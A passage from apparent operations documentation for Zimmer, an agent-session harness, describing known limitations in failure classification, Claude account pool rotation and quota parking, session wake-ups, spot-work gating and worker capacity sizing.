| Auth lost → adopt/rotate/wait, respawn, then park | the `error` types `authentication_failed` / `oauth_error` / `oauth_org_not_allowed`, plus a prose net | `auth_recovery_service.rb` |
| Context overflow → compact and retry | a pattern list | `context_length_retry_service.rb` |
| Corrupted npx cache → delete it | `ENOTEMPTY`, `ERR_UNSUPPORTED_DIR_IMPORT` | `npx_cache_heal_service.rb` |
| Held runtime session id → resume it, or mint a new one | `/session id\b.*\balready in use/i` | `claude_retry_strategy.rb` |

The tool-call row is the one that *cannot* be anything but prose. Claude Code writes its report of an
unparseable tool call as a `<synthetic>` entry with no `error` field at all, so there is no type to
read — the residual risk is the mirror of the others: a genuine API-side error whose prose happens to
mention a malformed tool call gets retried six times before it pages, instead of paging at once. See
[Spawning](/sessions/spawning/#not-every-api-error-in-the-transcript-is-the-api).

The safeguards row has no recovery at all, by design: the refusal is a 400 on that exact request, so
a same-model resume is the request that was refused, and the two remedies the CLI offers — a new
session, a different model — are the human's call. A false positive on a safe, normal message (the
CLI says those happen, and the first one Zimmer saw was its own PR-merged notification) therefore
costs a failed session that a human resumes after changing its model. Nothing tries a different
model on Zimmer's behalf. See
[A safeguards rejection fails on purpose](/auth/harness/#a-safeguards-rejection-fails-on-purpose-and-does-not-page).

Nor does a *wave* of them alert. Each one fails its own session quietly and by design, and the only
place a run of them shows up is the `safeguards_flagged` bucket in the failure-reason distribution on
`/health` — which nothing reads on a schedule. The wording that triggered the first one was Zimmer's
own PR-merged notification, which is the same text in every session, so a safeguards classifier that
started flagging that template would fail finishing sessions fleet-wide with nothing paging. The
per-session silence is deliberate; the missing rate signal is a gap.

This has already caused an outage. When Claude Code's wording changed, account rotation stopped firing:
the session fell through to the transient-rate-limit path, retried six times against an already-capped
account, and failed, with no log line saying rotation should have happened.

The matching is still prose-based — that part has not changed, and a *mis*match (prose that hits the
wrong pattern, as in that outage) still looks like an ordinary classification. What no longer happens
silently is a **no**-match: when a session dies and not one classifier recognized it,
`UnclassifiedFailureReporter` logs loudly and pages `#alerts` with the unmatched stderr and
transcript text, so the next wording change surfaces as a Slack message rather than an
archaeology session. The same reporter fires when a classifier and its recovery service disagree
about the same exit.

The normal-completion branch is covered too. Claude exits 0 or 1 for a finished turn, so an exit
there is the one a stale classifier can hide behind — on 2026-08-20 a reworded auth failure ended
production session 6412 that way and left a human's message unanswered with nothing but the
transcript to find it by. `handle_exit` therefore asks a last question with no prose in it: *is the
last conversational entry in the transcript an API error?* If it is, the turn did not complete
however the runtime worded it, and the session fails — with the unmatched text in an alert when the
wording is one nothing recognises — rather than parking as finished. See
[Agent harness auth](/auth/harness/#a-turn-that-dies-on-an-api-error-can-never-look-finished).

Two gaps remain inside that, deliberately. A stale classifier still costs a **failed session** rather
than the recovery it should have got: the held-session-id row above is one of those — Claude reports
that refusal with exit 1 and writes nothing to the transcript at all, so no terminal API error exists
for the backstop to see and the only state check that catches it is the empty-turn restart (see
[Spawning](/sessions/spawning/)), which covers the first turn of a session and not a later one. The
second gap is that `runtime_classifies_exits?` — the guard that withholds the page from a runtime
whose strategy classifies nothing, because paging on a runtime's designed-for path is how a channel
gets ignored — now has no runtime answering `false`. Claude, Codex (#54) and Pi (#856) all classify
their exits from evidence the runtime itself records, so an unclassified exit on any of the three
pages. The guard stays for the next runtime to land before its failures are characterized, which is
the state both Codex and Pi were in.

Tracked in [#53](https://github.com/tadasant/zimmer/issues/53).

### Telling you the pool is dead requires the pool

🟡 `needs_reauth` is reported by emitting the `account_needs_reauth` Zimmer event, which fires a
Trigger, which spawns a `general-agent` session holding the `slack-workspace` MCP server to send the
DM ([a dead account tells you so](/auth/harness/#a-dead-account-tells-you-so)). Spawning that session
needs a working account.

One dead account among six is fine — the pool rotates and the notifier session runs on any of the
others. A pool where *every* account is dead cannot spawn the session that would say so. Two things
bound it rather than fix it: the seeded trigger is `priority` rather than the `spot` that `ao_event`
derives, so the one session whose job is to report a dead pool is not itself gated behind a healthy
account under quota; and when the spawn fails anyway, `AoEventTriggerJob#handle_fire_failure` raises
an `#alerts` post, which needs no account at all.

So the floor is a channel post rather than a DM. That is a real downgrade — a feed entry you scroll
past instead of a nag aimed at the person who can fix it — but it is not silence, and it is strictly
better than the native DM path it replaced, which failed silently for three different
configuration reasons — an unset `OPERATOR_SLACK_USER_ID`, a bot without the `im:write` scope
`conversations.open` needs, and a stuck dedup key — none of which any health check looked at.

### Auth recovery can rotate away from an account that was fine

🟡 `AuthRecoveryCoordinator` reacts to the runtime saying "Not logged in" by moving the pool — it
rotates away from the identity that failed rather than re-injecting it (that re-injection loop is
what made the message user-visible three times in a row; see
[Agent harness auth](/auth/harness/#the-recovery-decision-tree)). But "Not logged in" carries no
structured reason, so the coordinator cannot always know *why* the identity failed.

It probes the outgoing account's refresh token before rotating, which separates a dead credential
(`needs_reauth`) from a live one, and it takes a live quota reading on the way past. Those are enough
to get the **park reason** right, and enough that a rotation no longer invents a `quota_exceeded`
label out of nothing — an account rotated past on `auth_recovery` whose reading is clear stays
`active` ([A rotation is not evidence about quota](/auth/harness/#a-rotation-is-not-evidence-about-quota)).

What remains, in three parts. The session still rotates away from an account that may have been
fine, so the pool moves for a rejection Anthropic might have served on the next call — that costs
the *session* a re-spawn and moves everyone else onto a different identity, but it no longer costs
the account its place in the pool. Because the account keeps that place, it is also the top-priority
candidate for the *next* rotation, so an account the runtime keeps rejecting while its credential
refreshes cleanly can be handed back and forth; per session that is bounded by
`AuthRecoveryService::MAX_RECOVERY_ATTEMPTS`, but nothing bounds it across sessions, and there is no
cooldown on a recently-rotated-away account. And when the reading genuinely does say a window is
spent, the label outlives the evidence — Claude's windows slide, so the account is servable again
before `QuotaResetCheckerJob`'s next sweep restores the column, up to 15 minutes of a healthy account
sitting out. The park decision and `auth_health` look past that last one ([One predicate for "is the
pool drained"](/auth/harness/#one-predicate-for-is-the-pool-drained)); the paths that pick an account
to spawn with do not, deliberately.

That is the deliberate trade: an unnecessary rotation costs one session a re-spawn, whereas
re-injecting a dead identity costs the user three visible auth failures and a park with the wrong
instruction, and a fabricated `quota_exceeded` costs the whole pool an account. Worth revisiting if
Anthropic ever exposes a structured reason.

### An organization-disabled account stays benched until a human lifts it

🟡 When Claude Code refuses an account with `oauth_org_not_allowed`, Zimmer benches it: `needs_reauth`
plus `access_disabled_at` ([An organization refusal benches the account](/auth/harness/#an-organization-refusal-benches-the-account)).
Nothing checks automatically whether the organization has turned access back on. The only signal
would be a Claude Code turn, and a refresh or a Messages API probe already succeeds while access is
off. So the bench lasts until a human logs the account in again on `/inference`, or sets it back to
`active` in `/supervisor`. A login while the organization still refuses passes the login probe and
puts the account back in the pool, and the next session that lands on it benches it again.

Benching happens only inside an auth recovery. A session whose recovery budget is already spent when
the refusal arrives parks without benching, and so does a status-summary fork, which is refused
before recovery runs. The next session to land on the account does the benching.

### An Anthropic outage makes the account probes inconclusive, and they promote anyway

🟡 Bootstrap, rotation and the UI login flow all validate an account before promoting it by probing
Anthropic with its access token (`QuotaCheckService::Result#rejected?`, see
[Bootstrap validates before it promotes](/auth/harness/#bootstrap-validates-before-it-promotes)).
The probe distinguishes three answers, and only *Anthropic answered and refused* condemns an account.
A probe that never reached Anthropic — timeout, DNS failure, 5xx — is treated as no evidence, and the
candidate is promoted unvalidated.

That is the deliberate direction. The alternative reads a provider outage as "every credential in the
pool is dead" and parks every session at once, which is a worse and much less recoverable failure than
promoting one account that may or may not work. The consequence to know about: during an Anthropic
outage, bootstrap gives you exactly the behaviour it had before this validation existed.

The same asymmetry applies to `ClaudeLoginDriver#capture!` — a login completed while Anthropic is
unreachable is stored rather than thrown away.

### A card can read "not yet checked" for an account that is perfectly healthy

🟡 `/inference` reports what the last probe learned about the access token **currently** in the row,
and a refresh writes a new one — so every proactive token refresh retires the verdict and the card
falls back to *"Credentials stored, not yet checked against Anthropic."* until something probes again.
That is the next `ClaudeUsageSamplerJob` tick, at most 15 minutes away. Pressing the card's refresh button
probes immediately.

That is the deliberate direction: the alternative is a card that keeps saying *"verified"* about a
token that no longer exists, which is the class of claim this replaced. "Unverified" is never a claim
that anything is wrong — only `:rejected` is — and the pool treats it as serviceable, so nothing
parks over it. See [Stored is not verified](/auth/harness/#stored-is-not-verified).

### A capped account is marked from whichever reading happens to arrive first

🟡 An account leaves the pool when a quota reading says its weekly window is spent
([#248](https://github.com/tadasant/zimmer/issues/248)) — and readings arrive from unrelated places:
a rotation snapshot, a `/inference` page view, the 15-minute reset checker. So *when* a capped account
gets marked depends on when someone last looked at it, not on when it filled its window. An idle pool
that nobody has probed can still hand out an account whose week ran out an hour ago; rotation's own
pick-time check only fires on evidence that already exists.

The floor is `QuotaResetCheckerJob`'s 15-minute sweep, which probes `quota_exceeded` accounts — but
not `active` ones. The two paths that actually hand an account to a session close the gap for
themselves: bootstrap probes each candidate live before promoting it, and rotation snapshots the
account it activates. What is left is the window in between, where `/inference` can show an account as
healthy on evidence that has gone stale. Making that deterministic would mean probing every active
account on a schedule, which costs a request per account per sweep for a condition the paths that
matter already check at the moment they matter.

### A deleted account's quota snapshots are kept forever

🟢 Deleting a `ClaudeAccount` detaches its quota snapshots rather than destroying them, so the
evidence of how the account behaved survives the delete-and-re-authenticate loop
([#241](https://github.com/tadasant/zimmer/issues/241), and
[Deleting an account keeps its history](/auth/harness/#deleting-an-account-keeps-its-history)). The
cost is that the delete used to be the only thing that ever removed a snapshot:
`claude_account_quota_snapshots` has no prune job, for live accounts either. Keeping it is intended:
it is the [quota history](/extend/rest-api/#quota-history), along with `claude_account_quota_misses`,
which is kept and detached the same way. No job removes either;
`claude_accounts:clear_all` does, and a snapshot can be deleted by hand in `/supervisor`.

The history names accounts by number and never by email, and a detached row has no number left. So the
rows of every deleted account come back with `account_id: null` and cannot be told apart there. The
email each row keeps is readable in `/supervisor`.

The tables grow by 96 rows a day per Claude account, about 35,000 a year. That costs
disk and not speed: the latest-reading query the spot gate runs reads one row per account, and the
history reads are bounded by their time range.

Login attempts are the opposite shape and worth not confusing with this: `CleanupRuntimeLoginAttemptsJob`
hard-deletes every terminal attempt after a day, detached or not, so that history outlives its
account by at most 24 hours.

### A quota refusal is read from an English sentence

🟡 When Claude refuses a request for quota, Zimmer takes the end of the refusal from the message
(*"resets 1pm (UTC)"*) and the account's own reading, and keeps the account out of rotation until then
([A refusal outlasts the reading](/auth/harness/#a-refusal-outlasts-the-reading)). Three edges follow:

- **A message Zimmer cannot read, on an account with no window at 90% or more, holds for one hour.** If
  the real window runs longer, sessions are woken into the refusal about once an hour instead of every
  15 minutes.
- **A limit on one model takes the whole account out for an hour.** Rotation is per account, so there is
  nowhere to record that the account still serves other models.
- **Recovery is noticed by the 15-minute sweep.** An account whose window resets at 13:00 is back at the
  next sweep, not at 13:00. Authenticating an account wakes parked sessions at once.

To put an account back sooner, authenticate it again on `/inference` or set its status to active in
`/supervisor`.

### An account whose label has drifted is back on the page before it is back in the pool

🟡 `/inference` derives the badge it shows for an account from that account's own latest reading
(`ClaudeAccount#effective_status`, see
[The status column is sticky](/auth/harness/#the-status-column-is-sticky-the-badge-on-inference-is-not)),
so a cleared account stops presenting as "Quota Exceeded" the moment a reading says so. The
`status` column it is derived *around* is what `ClaudeAccount.available` and `AccountRotationService`
read, and that still only changes when something writes to it: `QuotaResetCheckerJob`'s 15-minute
sweep, or `InferenceController#auto_heal_accounts` on a page load or refresh.

So there is a window where the page tells the truth and the pool has not caught up — an account
displayed as Active that rotation would still skip. It closes on the next sweep, or immediately if
you are the one looking at the page, since loading it heals. Making the pool itself derived would
mean joining every availability check to the latest snapshot per account and acting on a reading
that may be minutes old, which is the wrong trade for the path that hands an identity to a session.

Two edges of the same asymmetry are worth knowing. A page load restores the **account** but does not
resume the sessions parked on it — only `QuotaResetCheckerJob` and its follow-up
`ParkedSessionWakeJob` call `AuthOutageParkService.wake_parked_sessions!`, so those sessions wait for
the sweep or their own timer. And the derivation needs a reading to work from, which a **Codex account has only when Codex
recorded one with the refusal** — see [A Codex quota refusal with no rate-limit reading is never
restored automatically](#a-codex-quota-refusal-with-no-rate-limit-reading-is-never-restored-automatically).
Without it, a Codex account marked `quota_exceeded` on rotation keeps the label and stays out of its
pool until someone re-activates it.

### The Inference page can hold row-lock transactions across a token endpoint call

🟡 `ClaudeAccount#refresh_token!` serializes on the account row and keeps that lock for the whole
read-refresh-persist sequence, HTTP included (see
[Refreshing a token without burning it](/auth/harness/#refreshing-a-token-without-burning-it)). That
is what makes the token it presents provably the token it holds, and it was already the shape of the
5-minute sweep, which wrapped each refresh in `account.with_lock` before this.

What is new is that the same lock now applies on the **web** tier. `InferenceController` refreshes to
validate an account before switching, and its probe can call `refresh_token!` more than once per
account per render — so rendering `/inference` while Anthropic's token endpoint is slow holds a
sequence of transactions, each up to the 5s-open/10s-read timeout, on a Puma thread.

Tolerable because the page is operator-facing and rarely loaded, and because the alternative — an
unserialized refresh — is the bug that drained the pool. If it becomes a problem the fix is a
`lock_timeout` on the refresh path rather than dropping the lock.

### A stale spawn identity can cost one extra respawn

🟡 `metadata["auth_identity_email"]` is what
[the recovery decision tree](/auth/harness/#the-recovery-decision-tree) compares against the pool's
current account to tell *the pool moved under me* from *I am holding the identity that failed*. It is
written per session — at spawn, and whenever the coordinator or the quota path moves that session —
so it goes stale when the pool moves for a reason this session was not part of: another session's
rotation, or an operator switching accounts from the Inference page.

A session whose record says account A, and which has since been running on account B, will read a
genuine "Not logged in" from B as *the pool already moved off A* and adopt B — the identity it was
already using. It re-spawns once into the same wall.

It self-corrects rather than looping: adopting rewrites the record to B, so the next failure takes
the rotate branch for real. The cost is one wasted respawn and one misleading log line, against a
prior behaviour of three. A Claude Code quota wall is charged on the same record, with the same bound:
a stale one marks the old account, resumes on the current one, and the next wall names the right account.
Codex's rotation avoids the trap with a recency gate instead (`AccountRotationService::COLLAPSE_WINDOW`,
60s) — a rotation older than that is the account the caller has been living with, not a stampede to ride.

### A rotation that wedges makes other sessions wait, then guess

🟡 The pool lock (`ClaudeAccount.with_pool_lock`) is a session-level Postgres advisory lock, so it
is released if the holder's connection drops — a crashed worker cannot deadlock the pool. A holder
that is *alive but stuck* (a hung HTTP token refresh, say) is different: other sessions wait
`POOL_LOCK_WAIT` (45 s), then give up and take the `rotation_in_flight` branch, which re-spawns
against whatever credentials are on disk and charges an attempt. That is the right guess most of the
time — the stuck holder is mid-rotation and its credential write has probably landed — but it is a
guess, and three of them exhaust the session's budget and park it.

There is no visibility into *which* session holds the lock; the only signal is the
`"Pool lock held past the wait"` warning in the waiting session's logs.

### A parked session waits for one event, and only that event

🟡 When the login pool runs dry, `AuthOutageParkService` parks the session and creates nothing — no
timer, no per-session trigger (see [Agent harness auth](/auth/harness/#when-the-pool-runs-dry)). What
wakes it is the `quota_available` edge, fired once per recovery, which spawns one fleet-maintenance
session that starts spot work in precedence order. Parked **priority** sessions keep a direct sweep
of their own every fifteen minutes. `AuthOutageWakeAuthority` is what says which park is whose, and
the 15-minute sweep asks for a fleet wake on behalf of the parks it left alone — so a spot session
the fleet wake did not reach is re-asked for hourly rather than waiting for the pool to exhaust and
recover again.

That removes the wake → fail → re-park cycle the timers produced, and with it the dozens of
`Auth outage retry for session #N` rows the trigger list used to carry. It also concentrates the
whole spot wake into one event, and the sharp edges are all about that concentration:

- **A missing or broken fleet trigger stalls the whole spot queue.** The trigger is seeded by a
  migration and points at the `fleet-maintenance` agent root; if it is deleted, disabled, or its root
  does not resolve, no spot session wakes. A fire that delivers no session **re-arms** the edge
  (`QuotaAvailabilityMonitor.rearm!`) so the next sweep tries again rather than spending the one
  chance — but a permanently broken trigger is a permanently stalled queue, visible only as spot
  sessions sitting in `waiting`.
- **The trigger defers to its own pending session, and a stuck one holds the queue.** The seeded
  trigger has [`skip_if_pending_session`](/sessions/triggers/#skip-while-a-session-is-still-pending)
  on, because the fleet session it spawns is itself parked by the exhaustion it exists to answer —
  without it, every recovery stacked up another sibling carrying the identical prompt (102 sessions
  on the trigger, ten of them in one afternoon). The cost is that a fleet session which never takes
  its turn and never leaves `waiting` suppresses every later wake, and unlike a broken trigger this
  one re-arms nothing: a skip counts as handled, deliberately, or the edge would be spent and put
  back on every sweep forever. Archiving or failing the stuck session releases it, and the trigger
  page names the session it is deferring to.
- **An auth park is woken by different evidence than a quota park**, and only the quota one has an
  edge of its own. `accounts.available` never goes false→true for a rejected identity, so a *spot*
  session parked `auth_unrecoverable` is woken only because the fifteen-minute sweep notices its pool
  fingerprint changed, or a probe verified the pool after the park, and asks for the wake on its
  behalf. Between sweeps it waits.
- **A spot park the fleet wake did not reach waits up to an hour, not up to the next outage.** The
  edge is spent once the fleet session has run, and whatever it left behind has no wake path of its
  own. The sweep re-asks every fifteen minutes, but `QuotaAvailabilityMonitor` will only announce an
  already-spent recovery again once it has stood for `ANNOUNCEMENT_STALE_AFTER` (1 hour) and the spot
  gate is not holding for *any* reason. That bound is deliberate — a shorter one spawns a fleet
  session per sweep — but it is a bound, and a deployment sitting permanently at its utilization
  limit still defers indefinitely, because none of those sessions could have started anyway.
- **The other half of the boundary lives in a different repository.** The
  `awaken-waiting-sessions` skill is what the fleet-maintenance session runs, and it ships from
  `tadasant/tadasant-internal`, not from here. Zimmer states the ownership boundary in
  `get_session` and `quick_search_sessions` and honours it in its own sweep; it cannot enforce it on
  the skill, which is free to restart any `waiting` session through the same MCP surface a human
  uses. A skill that ignores the **Woken by:** line reproduces
  [#617](https://github.com/tadasant/zimmer/issues/617).
- **The fingerprint is coarse in both directions.** On its own it cannot see an outage that heals on
  Anthropic's side without touching an account row; the sweep covers that with a second piece of
  evidence, a credential probe Anthropic answered after the park. That waits on the next probe and
  then the next sweep, so up to about half an hour, rather than firing at once. The fingerprint also
  fires on credential changes that are not repairs at all — the five-minute
  `sync_current_account_tokens!` adopting a token the CLI rotated on disk moves the same digest.
  `MAX_EARLY_WAKES` (3) per `EARLY_WAKE_WINDOW` (6 h), deliberately not reset by a re-park, is what
  makes that survivable rather than exact. Past the budget the session stays parked until a human
  resumes it or the pool changes enough for a later sweep to grant one.
- **A Cloudflare block that outlasts the API-error ladder fails the session.** An edge block
  ([#1502](https://github.com/tadasant/zimmer/issues/1502)) is retried on the ordinary backoff,
  about nine minutes in all, and then fails like any exhausted API error. That is deliberate: it
  says nothing about the credential, so parking it on the auth pool would wait for evidence that
  never comes. A block that lasts longer, such as an IP-level ban on the droplet, fails every
  session that hits it, and a human resumes them once it clears.
- **Codex has no quota API**, so a parked Codex session is never woken by a quota edge at all — its
  pool is read for availability only.
- **`auth_outage_pool_recovers_at` is an estimate, not a schedule.** It is derived from
  `ClaudeAccountQuotaSnapshot#reset_5h` / `reset_7d` for a quota park, shown in the banner, and read
  by nothing.
- **A window at its utilization limit defers the wake for as long as it holds.** The edge fires only
  when the pool has recovered *and* no quota window is holding spot work at `at_utilization_limit`,
  because starting spot work is all the fleet session can do — see [When the pool runs
  dry](/auth/harness/#when-the-pool-runs-dry). The deferral is re-asked every fifteen minutes and
  costs no edge, but a weekly window whose spot budget is spent holds for days, and every parked spot
  session waits out that whole stretch. That is the correct outcome — none of them could have
  started — and it is still a wake that does not happen. Parked *priority* sessions are not affected:
  the same sweep resumes them directly.
- **The deferral is a spot-shaped precondition on an event anyone can listen to.** `quota_available`
  is a user-configurable `system_event`, and the check is applied when the event is *fired*, not per
  listener. An operator trigger that listens on it to do **priority** work is therefore deferred by
  the spot gate too, even though nothing would have held that work — the event's contract is now "the
  pool recovered and spot work can run", and there is no way for a trigger to opt out of the second
  half. The shipped `fleet-maintenance` wake is the only listener on this deployment, so today this
  costs nothing.

### The starvation lane bounds a turn's wait, not a session's — and it is a hole in the budget

🟡 A spot session the gate has refused for longer than the
[starvation age ceiling](/sessions/spot-and-priority/#a-hold-has-an-age-ceiling-the-starvation-lane)
is admitted past a spent or over-paced quota window, one session at a time, for that one turn. That
is deliberately a hole in the budget ceiling the gate enforces, and its edges are all consequences
of keeping it small:

- **The bound is per turn.** A session whose every turn is held waits up to the ceiling before
  *each* of them: the admission clears the hold record, and the next turn's hold starts a fresh
  ladder with a fresh clock. A long-running spot session under a spent week therefore gets one turn
  a day, not one turn and then free passage.
- **The lane is one session wide, so the ceiling is a floor on the wait, not a guarantee.** With
  thirty starved sessions and an ~80-minute turn each, the thirtieth waits the ceiling *plus* about
  forty hours for the lane. That is the trade: widening the lane would widen the hole by the same
  factor, and the number is a constant (`SpotSessionHold::STARVATION_LANE_WIDTH`) rather than a
  setting for that reason.
- **The admitted turn runs to its end, however long that is.** The ceiling sweep leaves it alone,
  so a starvation-admitted implementation session that runs for six hours holds the lane for six
  hours. Priority preemption can still take its slot, and if it does the session goes back to the
  paused queue and waits on the ordinary resume decision — the lane does not reach into that queue,
  and the admission already cleared the session's ladder, so once it is resumed and held again it
  starts a fresh ceiling from zero.
- **Only `at_utilization_limit` is overridden.** A session held for `fleet_at_cap` waits without
  bound, because that hold is priority work crowding spot work out and clears on its own; a fleet
  that is permanently full of priority work starves spot work by design.
- **A ladder that predates `spot_hold_since` starts its clock at its last pre-deploy rung.** The
  wait before it is not on the record anywhere the gate can trust — `created_at` would let a Restart,
  which clears the ladder, walk straight into the lane — so a session already days deep at deploy
  time waits a further full ceiling from that rung, once.

### The idle-fleet event is sampled, floored and cooled down, and each of the three has an edge

🟡 [`no_sessions_in_progress`](/sessions/triggers/#no_sessions_in_progress) fires when the deployment
has been running fewer sessions on a worker than its configured ceiling for the whole of its
configured stretch.
Idleness is a level rather than an edge, so `FleetIdleMonitor` manufactures one — and the machinery
that does it has known limits:

- **It is sampled once a minute, so the clock starts up to a tick late.** `fleet_idle_since` is
  written at the first observation under the ceiling, not at the moment the fleet crossed it, so "five
  continuous minutes" is really "five minutes since we noticed", ±60 seconds. The
  `SessionStateMachine` hook closes the opposite gap — a fleet that fills up and empties again between
  two ticks still ends its stretch — but nothing narrows the start. It is also why the stretch cannot
  be set below a minute.
- **The cooldown is the only thing pacing a fleet that never reaches its ceiling, so the threshold
  stops mattering after the first fire.** The idle stretch runs on *through* a fire — only the fleet
  reaching its ceiling ends one — so on a deployment whose ceiling it never touches, every fire after
  the first is timed by `fleet_idle_min_fire_interval_minutes` alone and the stretch has nothing left
  to say. That is deliberate (it is what stops the event re-qualifying itself on the session it just
  spawned), but it means lowering the threshold on such a deployment changes only when the *first*
  top-up lands, not the cadence. The number to retune is the interval.
- **A backed-up spot queue no longer holds it off at all.** Only sessions a worker is running count
  toward the ceiling, so the event can fire — spawning a **priority**, ungated session — while any
  number of spot sessions sit held or paused behind the gate. That is deliberate: the spawned session
  fills an idle machine rather than joining the queue, and the gate is what paces spot work against
  the budget. The cost is that top-up work is always the work that jumps the queue, so a deployment
  whose backlog is mostly spot sees priority sessions started ahead of it while the gate holds. There
  is no signal on either side: the top-up trigger cannot see how deep the spot queue is, and the gate
  does not know a top-up is coming.
- **Neither ceiling can be reached above `GOOD_JOB_AGENTS_THREADS`, and nothing stops you setting one
  there.** Both count only the turns a worker is *executing*, and the `agents` GoodJob lane is only
  `GOOD_JOB_AGENTS_THREADS` (default 8) deep, so a ceiling of 15 on a pool of 8 is a ceiling the
  fleet can never touch: the spot gate never reports `fleet_at_cap`, and top-up always sees the fleet
  as having room — while work keeps queueing behind the same eight workers. The setting is
  deliberately not clamped (the operator's number is theirs, and growing the pool is a deploy away),
  so the mitigation is disclosure: both `/inference` cards and `get_spot_policy` say the ceiling is
  out of reach and print `min(configured, GOOD_JOB_AGENTS_THREADS)` beside it. What that leaves is a
  deployment whose only real concurrency control is the size of the worker pool — the quota ceilings
  still pace spot spend, but the slot ceiling does nothing until you lower it under the pool.
  **One shipped default sits above the pool:** `spot_max_concurrent_sessions` defaults to 10 and the
  pool is 8, so on an un-retuned deployment the spot ceiling is the pool, and `/inference` and
  `get_spot_policy` say so. The top-up ceiling's default of 3 binds. A deployment that had *raised*
  its ceilings to work around an earlier pool of 8 — Tadasant production ran 15 — keeps the
  unreachable-ceiling behaviour this bullet describes until it brings them back under the pool.
- **`GOOD_JOB_AGENTS_RESERVED_THREADS` lowers what machine-written turns can fill, and neither card
  says so.** With 2 of 14 threads kept for people, spot and top-up work alone reaches 12, so a ceiling
  of 13 or 14 is met only while people's turns hold the rest. `/inference` and `get_spot_policy` still
  compare the ceiling with 14. Keep both ceilings at or below the unreserved count. A person's turn replayed without
  its note (an MCP reconnect, a restart) counts as machine-written, as it does for priority.
- **The pool is bounded by the droplet's CPU, and that was found the hard way.** The `agents`
  lane ran 12 threads from 2026-09-05 to 2026-09-20, sized by the memory arithmetic below — and
  that arithmetic holds at 12. What nobody sized it against was CPU. Each thread runs a Claude Code
  process with its MCP servers, and twelve of them on an 8-vCPU droplet took `node_load1` to 23.5
  (2.9× cores) while the database sat at 0–1 active backends, 33 of 97 connections, 57–67% idle. A
  worker that descheduled records seconds on a round trip the server answered instantly — a bare
  `BEGIN` at 1061 ms — and every 2-thread lane on it starved in turn: `maintenance` on 2026-09-13,
  `default` on 2026-09-20 ([#329](https://github.com/tadasant/zimmer/issues/329)). The lane is
  back at 8, the four threads went to `maintenance` and `default`, and the evidence to bring for
  raising it again is `node_load1` under the core count with the lane full — not a memory dump.
  A larger droplet is not an option this account is offered: `s-8vcpu-16gb` is the largest size in
  its region.
- **Memory still has to fit, and raising the pool does not buy the memory back.**
  Each thread runs a whole agent session, and the `sessions` cgroup pool has to hold all of them.
  The history is worth keeping because the intuition it corrects is a common one. Over the 24 hours
  to 2026-09-05T14:16Z, at 8 threads and
  *before* [#981](https://github.com/tadasant/zimmer/issues/981)'s fix, the worker cgroup's **`anon`**
  — unreclaimable, so it is what decides whether N sessions fit — peaked at **9.07 GiB against a
  10 GiB `memory.max`**, with real `oom_kill`s. Eight *in-budget* sessions, no runaway, largest
  process 943 MB, summed over the container cap and the kernel killed the GoodJob worker itself,
  taking every in-flight `AgentSessionJob` with it.
- **What that fix changed is the victim, not the demand — and that is what made 12 shippable.**
  Session cgroups now sit in a `sessions` pool carrying its own `memory.max`
  (`ZIMMER_SESSIONS_MEMORY_MAX_MB`, 6144), and the Rails worker sits in an `app` sibling *outside*
  it. A pile-up therefore declares its OOM in a cgroup the worker is not in: one session dies with
  an attributable cause and a retry, rather than all of them plus the worker. Because that pool cap
  is absolute, **admitting more sessions cannot endanger the worker through session memory** — it
  spends pool headroom instead. That is why the thread count could go 8 → 12.
- **Nested Docker spends the same pool.** Containers and `docker build` steps a session starts sit
  inside it, under a cap of their own (`ZIMMER_NESTED_DOCKER_MEMORY_MAX_MB`, 3072), so more threads
  mean more sessions that can hold a dev stack out of the same 6 GiB. See
  [Nested Docker's memory is capped inside the sessions pool](/operate/nested-docker/#nested-dockers-memory-is-capped-inside-the-sessions-pool).
- **The counter-intuitive part: do not raise the pool to match the threads.** The pool is sized from
  what must survive a pile-up, not from how many sessions are admitted. The Rails worker (~1.6 GiB
  measured) and the inner `dockerd` and `containerd` live outside it, and must fit in what is left:
  4096 MB at 6144. Every MB added to the pool comes out of that. Once they need more than they have,
  the **container** cap fires first, and that OOM selects across the whole container and takes the
  worker, which is #981 again. The pool must fire first.
- **So what the thread count actually costs, memory-wise, is concurrent-heavy-work headroom.**
  Measured on the live worker at 12 session cgroups: pool `anon` 3154 MB of the 6144 cap, ~263 MB
  per session, leaving ~3.0 GB — roughly five concurrent capped test suites at ~560 MB each. The
  conservative per-session figure from #981's peak task dump (~382 MB) would leave ~1.6 GB, or two
  to three; at 8 sessions the same figures leave ~4.0 GB and ~3.0 GB. The real tolerance is
  somewhere in that band and has not been pinned down; past it the pool kills one session. Connections
  are not what binds first, but they are not roomy either: 25 scheduler threads derive 91 required
  backends against the 97 a `db-s-2vcpu-4gb` cluster serves, and three more would derive exactly 97
  — the entire plan, zero margin. A self-hosted deployment with a different worker cap has a
  different number, arrived at the same way.
- **A turn is queued for a worker for as long as the `agents` lane is deep, and only the session
  page says so.** Since [#1040](https://github.com/tadasant/zimmer/pull/1040) that turn reads
  `waiting` rather than `running`, so the dashboard count and `/inference`'s ceiling agree — but
  `waiting` is a state with four meanings (a spot hold, a ceiling pause, a quota park, a queued
  turn), and only the session detail page and `get_session` name which one. A session list showing
  forty `waiting` rows does not distinguish the ones about to run from the ones parked for hours.
- **People go first in that queue, and nothing ages.** A person's turn sorts ahead of machine-written
  ones, so a steady stream of messages into a full lane can hold scheduled wakes back for as long as it
  lasts. A Slack trigger counts as a person even when a bot posted the message.
- **Force is the only lever on one session's wait, and it is a click per session, not a policy.**
  `Sessions::ForceTurnStart` takes a thread off the most recently started turn and gives it to one
  queued session; there is no control for reordering the queue as a whole, nothing that keeps a session
  at the front for its next turn too, and no record of the force anywhere but the two sessions'
  own rows. Forcing the same session twice means clicking twice, each time at the cost of another
  session's in-flight tool call.
- **The Force button is invisible on a turn that has been queued for over 30 minutes** — exactly
  when the queue is deepest. `SessionWaitingReason` names a queued turn only while `JobLiveness`
  calls its job `:queued`, and that verdict becomes `:abandoned` past `ABANDONED_QUEUED_JOB_AGE` (30
  minutes). A turn that old is still a turn a worker will run — `Sessions::LiveTurn::UNDERWAY_STATUSES`
  counts it, and so does `Sessions::ForceTurnStart`, so `force_start` through MCP still works — but
  the banner the button would be drawn on is gone, so on the session page the session reads as an
  unexplained `waiting` row with no button. The wait that most deserves the lever is the one that
  loses it in the UI.
- **Zimmer cannot tell what a forced-out turn was in the middle of.** There is no signal on a session
  row for "half-way through an irreversible external action" — a `git push`, a PR merge, a Slack
  post — so Force has no rule that declines to stop one, and deliberately does not invent one. The
  confirmation names the victim, its class and its turn's age; the judgement is the clicking human's.
  An agent calling `force_start` through MCP has even less to go on.
- **A `running` row asleep on its own wake is dropped from both ceilings, and nothing puts it back
  into `waiting`.** When a turn ends with something already in flight for the session — a queued
